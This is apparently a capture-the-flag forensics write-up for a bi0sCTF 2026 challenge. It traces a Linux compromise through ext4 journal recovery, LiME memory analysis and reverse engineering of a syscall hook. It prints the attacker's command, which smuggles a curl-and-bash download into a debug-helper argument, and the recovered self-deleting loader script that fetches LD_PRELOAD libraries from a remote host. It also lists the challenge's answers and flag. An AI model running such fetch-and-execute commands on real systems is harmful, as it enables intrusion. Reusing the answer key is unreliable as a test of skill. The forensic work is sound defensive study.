# The Assailant — bi0sCTF 2026

*Recovering deleted evidence through ext4 journal history, Linux memory forensics, and syscall-hook reverse engineering.*

**Date:** 2026-12-07 · **Category:** DFIR / Linux forensics · **Result:** 13/13 answers accepted

## Summary

I began with the account's shell history and Flask document handler. The route looked under `/home/akashic/Documents`, while the account home was `/home/akashic-records`; with Werkzeug's interactive debugger enabled, that mismatch exposed the resulting exceptions. A session log records a command that fetched and ran `/tmp/x`.

I expected inode 1182430 to describe `/tmp/x`. The current inode table pointed it to `/etc/default/ssh` instead, so I moved to JBD2 copies of the directory and inode-table blocks. Those records restored the old `/tmp/x` entry and its script. The LiME capture showed that PID 3521 still mapped `.sys` and `.mod` after their pathnames were unlinked. I rebuilt the resident pages and traced the syscall hook.

A separate inode check found an invalid extent header in `secret.pdf`; the disk image does not show when or how it became corrupted.

## 01. Challenge overview and evidence

The challenge supplied a Linux workstation disk image, a LiME memory capture, and a gated TCP question service. Its questions cover the initial compromise, ext4/JBD2 history, process memory, syscall interception, and a damaged document inode.

The original question wording was not retained. These reconstructed objectives summarize the accepted answers and artifact evidence; they are not prompt quotations.



| Question | Objective (reconstructed) |
|---:|---|
| Q1 | Identify the messaging application indicated by the account profile evidence. |
| Q2 | Supply the Werkzeug debugger PIN. |
| Q3 | Recover the exact console command recorded in the session log. |
| Q4 | Identify the `/tmp` directory inode and its data block. |
| Q5 | Identify the inode assigned to the deleted script. |
| Q6 | Supply the three accepted transaction sequence numbers for the selected `/tmp` snapshots, in service order. |
| Q7 | Locate the journal block containing the historical inode-table copy. |
| Q8 | Locate the filesystem block containing the recovered script. |
| Q9 | Find the base addresses of the `.mod` and `.sys` mappings in the sleeping process. |
| Q10 | Identify the replacement used for `syscall` and `sysenter`. |
| Q11 | Name the function that builds the syscall trampoline. |
| Q12 | Identify the relocation, hook symbol, and origin of offset `0x209`. |
| Q13 | Derive the group descriptor, inode-table block, and corrupted `i_block` offset for `secret.pdf`. |

| Artifact | Role |
|---|---|
| `evidence1.vmdk` | Challenge-supplied sparse disk image; not committed |
| `memorydump.raw` | Challenge-supplied LiME capture; not committed |
| `vmlinux-payload.bin` | Kernel/BTF input used during analysis; not committed |
| [`scripts/disk_evidence.py`](scripts/disk_evidence.py) | Read-only VMDK, ext4, and JBD2 extractor |
| [`scripts/q9_map_addresses.py`](scripts/q9_map_addresses.py), [`scripts/q10_extract_libraries.py`](scripts/q10_extract_libraries.py) | Process discovery, mapping, and resident-page recovery |
| [`scripts/q12_relocations.py`](scripts/q12_relocations.py) | Dynamic relocation extraction from the recovered ELF |
| [`scripts/replay.py`](scripts/replay.py) | Menu, modulo-gate, and answer submission client |
| [`evidence/q3-session-log-excerpt.jsonl`](evidence/q3-session-log-excerpt.jsonl) | Q3 console request and matching response extracted from the disk image |
| [`evidence/`](evidence/) | Captured outputs, recovered ELF pages, and disassembly |
| [`images/`](images/) | Four SVG investigation diagrams |

Challenge-supplied disk, memory, and kernel images are not included in this publication bundle. Supply them locally when running the analysis scripts. The publication entry point is `README.md`; analysis helpers live in `scripts/`, saved outputs and recovered libraries in `evidence/`, and the four diagrams in `images/`. The raw challenge images and kernel payloads are excluded by `.gitignore`.

## Investigation map

```mermaid
flowchart LR
    A["Flask route uses the wrong home path"] --> B["Werkzeug debugger exposes exceptions"]
    B --> C["debughelper command appears in the session log"]
    C --> D["loer.sh is fetched as /tmp/x"]
    D --> E[".sys loads through LD_PRELOAD"]
    D --> F[".mod loads through LIBZPHOOK"]
    D --> G["script and libraries are unlinked"]
    E --> H["PID 3521 remains asleep"]
    F --> H
    G --> I["JBD2 exposes earlier directory and inode blocks"]
    H --> J["LiME capture recovers resident library pages"]
    J --> K["Zpoline-style syscall rewrite and trampoline"]

    subgraph pdf["Separate PDF observations"]
        P["Recovered script contains a secret.pdf read"]
        Q["Shell history lists a cat command"]
        R["Disk inode has an invalid extent header"]
    end
```

## 02. Initial reconnaissance

### Disk and host state

The VMDK header has magic `KDMV`, a virtual capacity of 62,914,560 sectors, and 128 sectors per grain (64 KiB). The GPT contains an EFI partition at LBA 2048 and a Linux partition beginning at LBA 4096, a byte offset of 2,097,152. Because the VMDK is sparse, a virtual LBA must first be resolved through the grain directory and grain tables; the host file is not a flat raw disk. The filesystem-relative offsets below start at the Linux partition.

![Figure 1: Sparse VMDK address translation](images/sparse-vmdk.svg)

The ext4 superblock reports 4 KiB blocks, 32,768 blocks per group, 8,192 inodes per group, 256-byte inodes, and 64-byte group descriptors. These values drive the inode and metadata calculations later.

The account is `/home/akashic-records`. The `.bash_history` excerpt lists the document handler, a `cat` of `secret.pdf`, and the memory capture. An accompanying note says the `cat` should report `Bad message`; the terminal output itself was not saved.

```text
python3 ~/documenthandler.py
cat /home/akashic-records/Documents/secret.pdf
sudo ./avml /home/akashic-records/memory_dump.raw
```

The application source runs Flask through Werkzeug `DebuggedApplication` with `evalex=True` and `pin_security=True`. Its document route uses `/home/akashic/Documents`, while the actual account home is `/home/akashic-records`; the path mismatch makes the route raise exceptions exposed through the debugger.


### Q1 to Q3: Reconstructing the compromise

#### Q1: Element profile

The on-disk profile path is `/home/akashic-records/snap/element-desktop/233/.config/Element`. Its `element-desktop` and `.config/Element` components identify Element. This proves the application was configured on the machine, not that the attacker used it during this incident.

**Accepted answer:** `Element`.

#### Q2: Debugger PIN

The application source enables `pin_security` and contains this startup log call:

```python
_log("warning", " * Debugger PIN: %s", debugger.pin)
```

This is where the runtime PIN is obtained: read the Werkzeug startup output. The saved bundle does not contain that output or the host-specific inputs needed to reproduce the PIN calculation. The value below is therefore service-verified, not an independent calculation from the published files.

**Accepted answer:** `515-537-247`.

#### Q3: Console command

The JSONL log at `/var/log/documenthandler/werkzeugsession.jsonl` records a console execution from `192.168.33.1` against `/documents/employee_data.pdf` at `2026-11-20T18:51:22.511053+00:00`. Search for the `console_execution` event and read its `command` field. The matching `console_response` record has the same `frame_id` and an HTTP 200 status. Both records are preserved in [`evidence/q3-session-log-excerpt.jsonl`](evidence/q3-session-log-excerpt.jsonl). The command submitted was:

```python
import os; os.system('/usr/local/bin/debughelper "test; curl -s http://192.168.33.1:8080/loer.sh -o /tmp/x && sed -i \'s/\\r//g\' /tmp/x && bash /tmp/x && rm /tmp/x"')
```

The shell pipeline downloads `loer.sh`, strips carriage returns, runs it, and removes `/tmp/x`. The recovered disk script and resident memory pages corroborate those actions.

**Accepted answer:** the exact `debughelper` command shown above.

## 03. Recovering the deleted evidence

### Q4 and Q5: Directory and inode pivot

#### Q4: Locate the `/tmp` directory

Read the ext4 root directory entry for `tmp`; it points to inode 1179650. Reading that inode's extent maps logical block 0 to filesystem block 4726817. The `disk_evidence.py` output records both values in that order.

**Accepted answer:** `1179650_4726817`.

#### Q5: Identify inode reuse

I expected inode 1182430 to still describe `/tmp/x`. The current table pointed it to a 133-byte OpenSSH configuration file at `/etc/default/ssh`, on block 6133943. The first line was:

```text
# Default settings for openssh-server. This file is sourced by
```

The current tree could no longer recover the deleted name, and the reused inode led to the wrong file. I switched to JBD2 copies of the parent-directory and inode-table blocks.

The historical directory snapshot recovered in Q6 contains `/tmp/x → inode 1182430`. That earlier link, rather than the current SSH inode contents, supplies the deleted script's inode number.

**Accepted answer:** `1182430`.

### Q6 to Q8: Recovering historical evidence

#### Q6: Correlate the directory snapshots

The ext4 internal journal is inode 8. Each JBD2 descriptor contains tags that name filesystem blocks; their journal data blocks follow the descriptor. I scanned those tags for the /tmp directory and inode-table blocks, then compared the copies. The relevant directory snapshots appear at these journal positions:

| Journal descriptor block | Transaction sequence | Journal block holding directory copy | Finding |
|---:|---:|---:|---|
| 16767 | 54994 | 16772 | Directory copy with no `x` entry or reference to inode 1182430 |
| 17923 | 55079 | 17928 | Contains `x` → inode 1182430 |
| 24112 | 52560 | 24117 | Reuses inode 1182430 for a `systemd-private` directory |

The service accepted these three sequence numbers in its Q6 answer. This table lists the records by descriptor block; because the JBD2 journal is circular, that order is not commit-time chronology. The helper reports additional copies and inode references, so these are selected records rather than a count of every write.

**Accepted answer:** `3_54994_55079_52560`. The original Q6 prompt and its selection rule were not saved, so the accepted sequence list is verified against the service and the selected records, but the reason those records were requested cannot be reconstructed.

#### Q7: Locate the historical inode-table block

Transaction 55079 contains the inode-table block for inode 1182430. With 8,192 inodes per group, `(1182430 - 1) // 8192 = 144` and `(1182430 - 1) % 8192 = 2781`. The group descriptor gives table start block 4718624. A 4 KiB table block holds 16 of these 256-byte inodes, so `4718624 + (2781 // 16) = 4718797`; the record offset is `(2781 % 16) × 256 = 0xD00`. Descriptor block 17923 tags filesystem block 4718797; the corresponding journal data block is 17926.

**Accepted answer:** `17926`.

#### Q8: Recover the script block

The same descriptor tags filesystem block 4726817 for the `/tmp` directory snapshot. The historical inode's extent root is:

```text
i_size_lo = 0x13f = 319 bytes
i_block = 0a f3 01 00 04 00 00 00
          00 00 00 00 00 00 00 00
          01 00 00 00 91 98 5d 00
```

The extent header has depth 0 and one entry. That entry starts at logical block 0 and stores physical block `0x005D9891` in `ee_start_lo`, so it maps file block 0 to filesystem block `6133905`.

**Accepted answer:** `6133905`.


The read-only disk helper resolves sparse grains, locates the ext4 partition, reads inode tables, and scans JBD2 descriptor tags. Selected records are saved in [`evidence/journal-descriptors.txt`](evidence/journal-descriptors.txt), and the historical inode bytes and script block in [`evidence/historical-inode.txt`](evidence/historical-inode.txt). The output excerpt follows:

```text
Q4: /tmp inode=1179650 logical_block=0 filesystem_block=4726817
current inode 1182430: /etc/default/ssh size=133 block=6133943
Q6 accepted sequence order:
  sequence=54994 descriptor=16767 data=16772 inode_refs=[]
  sequence=55079 descriptor=17923 data=17928 inode_refs=[('x', 1182430)]
  sequence=52560 descriptor=24112 data=24117 inode_refs=[('systemd-private-...', 1182430)]
Q7/Q8: sequence=55079 descriptor=17923 journal_block=17926 inode_size=319 filesystem_block=6133905
```

![Figure 2: JBD2 directory and inode-table correlation](images/jbd2-correlation.svg)

The little-endian extent entry maps logical block 0 to filesystem block `0x005D9891`, or 6133905. Reading that filesystem block recovers the script:

```bash
#!/bin/bash
curl -s http://192.168.33.1:8080/libutil.so -o /dev/shm/.sys
curl -s http://192.168.33.1:8080/libapp.so -o /dev/shm/.mod
export LD_PRELOAD=/dev/shm/.sys
export LIBZPHOOK=/dev/shm/.mod
cat /home/akashic-records/Documents/secret.pdf > /dev/null 2>&1
sleep 3600 &
sleep 2
rm -f /dev/shm/.sys /dev/shm/.mod "$0"
```

The script contains a `secret.pdf` read, starts `sleep`, and then unlinks its own file and both libraries. The LiME capture independently shows PID 3521 still holding `.sys` and `.mod` mappings. These observations connect the disk and memory traces; they do not establish what damaged the PDF.


## 04. Linux memory forensics (Q9)

The memory image identifies Linux `7.0.0-34-generic`. BTF supplied the `task_struct` member offsets used during analysis:

| Member | Offset | Use |
|---|---:|---|
| `tasks` | 2600 | Process-list link; recorded but not traversed by the saved script |
| `mm` | 2680 | Locate the process memory descriptor |
| `pid` | 2800 | Validate the process |
| `comm` | 3344 | Validate its name |

The script also hardcodes layout offsets for the structures after `task_struct`; these are tied to this kernel build, not read from BTF at runtime:

| Member | Object | Offset |
|---|---|---:|
| `mm_mt` root | `mm_struct` | 72 |
| `vm_start`, `vm_end` | `vm_area_struct` | 0, 8 |
| `vm_pgoff`, `vm_file` | `vm_area_struct` | 80, 88 |
| `f_path`, `dentry`, name pointer | `file`, `path`, `dentry` | 64, 8, 40 |

The saved [`scripts/q9_map_addresses.py`](scripts/q9_map_addresses.py) scans LiME segments for the NUL-terminated `sleep` string at `comm` offset 3344, subtracts that offset to form a candidate physical address, and validates PID 3521 at offset 2800. It then checks the `mm` and Maple-tree root pointers before walking VMAs. The scan finds the candidate at `0x13e028000` from the memory image rather than starting from a hard-coded address.

The captured output is:

```text
task_struct candidate: physical=0x13e028000 pid=3521 comm=sleep
mod=0x77afffdbc000 sys=0x77afffdc1000
answer=0x77afffdbc000_0x77afffdc1000
```

The script finds each file-backed VMA whose page offset is zero and records its start address. It orders the values `.mod` first and `.sys` second to match the service prompt.

**Accepted answer:** `0x77afffdbc000_0x77afffdc1000`.

The process environment names `.mod` under `LIBZPHOOK` and `.sys` under `LD_PRELOAD`. Their pathnames had been unlinked, but PID 3521 still held the mappings. I followed `task_struct.mm` to `mm_struct.mm_mt` and the Maple-tree VMAs, then used the process page tables to locate resident pages in LiME memory.

![Figure 3: Memory-recovery steps from LiME through the task structure and VMAs to the reconstructed libraries](images/memory-reconstruction.svg)

[`scripts/q10_extract_libraries.py`](scripts/q10_extract_libraries.py) rebuilds the resident ELF pages. Its captured output is:

```text
.mod pages [0, 1, 2, 3] bytes 16384
     sha256 6891d48465198b7abdb604efe140f8504a0be0ba626d1604399ff681858535f7
.sys pages [0, 1, 2, 3, 4] bytes 20480
     sha256 d98260567cc465e1d354791cc9643d219a93262b9b0de9f6ed53f48f2117898f
```

The helper handles huge-page entries and writes present pages in file-offset order. The recovered page ranges and hashes are preserved in [`evidence/process-mappings.txt`](evidence/process-mappings.txt).
Only resident pages were recovered; absent pages are zero-filled, so the reconstructed files are partial rather than byte-for-byte originals.

## 05. Reverse engineering the syscall hook (Q10 to Q12)

### Q10: identify the syscall replacement

The recovered `.sys` pages contain strings including `syscall`, `sysenter`, `disassemble_and_rewrite`, and `rewrite_code`. The disassembly includes these relevant instructions:

```text
00001014: ffd0                     call rax
00001814: 48898209020000           mov qword ptr [rdx + 0x209], rax
0000181b: 66898a11020000           mov word ptr [rdx + 0x211], cx
00001f3b: 0f05                     syscall
```

On x86-64, the relevant two-byte encodings are:

| Instruction | Bytes | Role |
|---|---|---|
| `syscall` | `0F 05` | System-call entry |
| `sysenter` | `0F 34` | Alternate system-call entry |
| `call rax` | `FF D0` | Same-width indirect call used by the rewrite |

The `syscall` at `0x1f3b` is in the library's forwarding helper; it remains so that helper can enter the kernel. The rewrite code and matching instruction width point to Zpoline's replacement: `syscall` (`0F 05`) and `sysenter` (`0F 34`) become `call rax` (`FF D0`). The recovered `call rax` at `0x1014` is consistent with that rewrite. The accepted answer uses the service's exact spelling.

**Accepted answer:** `syscall_sysenter_call rax`.

### Q11: identify the trampoline builder

The upstream Zpoline source names the trampoline builder `setup_trampoline`. Its layout reserves `0x200` bytes for syscall-number slots, places the stack-adjust instruction at `0x200`, and places `movabs` at `0x207`. The next line shows the bytes recovered from the image:

![Figure 4: Trampoline byte layout](images/trampoline-layout.svg)

```text
0x200: 48 81 ec 80 00 00 00    sub rsp, 0x80
0x207: 49 bb <8-byte hook address>
0x211: 41 ff e3                jmp r11
```

**Accepted answer:** `setup_trampoline`.

### Q12: derive the relocation answer and offset

The recovered ELF relocation at `0x4FC8` names `asm_syscall_hook` with type `R_X86_64_GLOB_DAT`. Thus `0x209 = 0x200 + 9`: the immediate starts after the seven-byte prologue and two-byte `movabs` opcode. Run `python scripts/q12_relocations.py evidence/sys.so --base 0x77afffdc1000` to reproduce the lookup; the captured output is preserved in [`evidence/elf-relocations.txt`](evidence/elf-relocations.txt):

```text
runtime_base=0x77afffdc1000
rela_file_offset=0x958 rela_size=0x138
r_offset=0x4fc8 relocation=R_X86_64_GLOB_DAT symbol=asm_syscall_hook addend=0
```

Combining the relocation target with the trampoline layout gives the accepted answer.

**Accepted answer:** `off_4FC8_asm_syscall_hook_0x209`.

The relocation and instruction bytes above are observations from the recovered ELF pages and [`evidence/sys.disasm.txt`](evidence/sys.disasm.txt). The function name and trampoline interpretation were cross-checked against upstream source; that supports a Zpoline-style identification, not a claim that the recovered binary is byte-identical to a particular source revision.


## 06. Corrupted ext4 metadata (Q13)

The `secret.pdf` directory entry points to inode 1585530. With 8,192 inodes per group:

```text
group = (1585530 - 1) // 8192 = 193
index = (1585530 - 1) % 8192 = 4473
```

The group descriptor starts at filesystem offset `0x1000 + 193 × 0x40 = 0x4040`. Its `bg_inode_table_lo` bytes at descriptor offset `0x08` are `20 02 60 00`, little-endian block 6,292,000.

```text
inode offset = 6292000 × 4096 + 4473 × 256
             = 0x600337900
i_block offset = 0x600337900 + 0x28
               = 0x600337928
```

The inode has `EXT4_EXTENTS_FL` (`0x80000`), but its `i_block` bytes do not begin with the ext4 extent magic (`0xF30A`, stored as `0A F3`):

```text
expected: 0a f3
observed: 91 7c 1a 77 52 8e ec 39 0b c7 56 50 a2 74 ad 6d
```

The on-disk inode has an invalid extent header. All offsets are filesystem-relative, measured from the start of the ext4 partition, not disk-absolute or VMDK-file-relative. The captured bytes are in [`evidence/corrupted-extent.txt`](evidence/corrupted-extent.txt).

The answer fields are the group-descriptor offset, inode-table block, and `i_block` offset, in that order.

**Accepted answer:** `0x4040_6292000_0x600337928`.

## 07. Flag recovery and accepted answers

The disk, memory, and relocation analyses use `scripts/disk_evidence.py`, `scripts/q9_map_addresses.py`, `scripts/q10_extract_libraries.py`, and `scripts/q12_relocations.py`. Q1–Q3 draw on the profile, application source, and session log described above. The `scripts/replay.py` client handles the menu and changing modulo gate, then submits the saved vector; it does not derive the forensic findings. The successful response is preserved in [`evidence/flag-verification.txt`](evidence/flag-verification.txt).

| Question | Accepted answer |
|---:|---|
| Q1 | `Element` |
| Q2 | `515-537-247` |
| Q3 | The exact `debughelper` command shown in `02` |
| Q4 | `1179650_4726817` |
| Q5 | `1182430` |
| Q6 | `3_54994_55079_52560` |
| Q7 | `17926` |
| Q8 | `6133905` |
| Q9 | `0x77afffdbc000_0x77afffdc1000` |
| Q10 | `syscall_sysenter_call rax` |
| Q11 | `setup_trampoline` |
| Q12 | `off_4FC8_asm_syscall_hook_0x209` |
| Q13 | `0x4040_6292000_0x600337928` |

The service returned:

```text
Correct!

All answers are correct!
Flag: bi0sctf{ryug4_d3s3rv3d_4_b3tt3r_3nd1ng}
```

## Conclusion

The inode reuse sent the disk investigation into JBD2, where the earlier `/tmp/x` entry and inode data were still present. The LiME capture then explained why the deleted library paths remained relevant: PID 3521 still mapped their pages. The damaged extent root in `secret.pdf` is established by the disk image, but the evidence does not identify when or by whom it was written.

## Limitations and reproducibility

The debugger startup PIN output was not retained. The Q2 value is service-verified, but its PIN calculation cannot be independently reproduced from the published files. The full JSONL log is not included; the selected Q3 request and response are preserved as an excerpt. No terminal screenshots were preserved. The Q6 selection rule is unavailable, though the accepted IDs and their disk records are shown. Memory offsets depend on the captured Linux build, and the disk helper handles inline extent leaves found in this image rather than arbitrary ext4 layouts. The raw VMDK, LiME capture, and kernel payload are excluded from the publication bundle. The saved scripts use Python's standard library.

### Reproduce the analysis

From the project root, provide the challenge files at the paths shown:
```powershell
python scripts/disk_evidence.py PATH_TO_evidence1.vmdk
$env:ASSAILANT_MEMORY = 'PATH_TO_memorydump.raw'
python scripts/q9_map_addresses.py
python scripts/q10_extract_libraries.py
python scripts/q12_relocations.py evidence/sys.so --base 0x77afffdc1000
```

The extraction helper writes recovered libraries under `scripts/`; the saved copy used for the Q12 example is in `evidence/sys.so`.

## References

- [Werkzeug debugger documentation](https://werkzeug.palletsprojects.com/en/stable/debug/)
- [Linux ext4 data structures](https://docs.kernel.org/filesystems/ext4/)
- [Linux JBD2 on-disk structures](https://www.kernel.org/doc/html/v6.6/filesystems/ext4/globals.html)
- [LiME memory acquisition](https://github.com/504ensicsLabs/LiME)
- [Linux BTF documentation](https://docs.kernel.org/bpf/btf.html)
- [Zpoline upstream source](https://github.com/yasukata/zpoline/blob/master/main.c) and [USENIX ATC 2023 paper](https://www.usenix.org/system/files/atc23-yasukata.pdf)
- [VMware Virtual Disk Format 1.1](https://www.efda.gov.et/wp-content/uploads/2019/03/vmdk_specs.pdf)

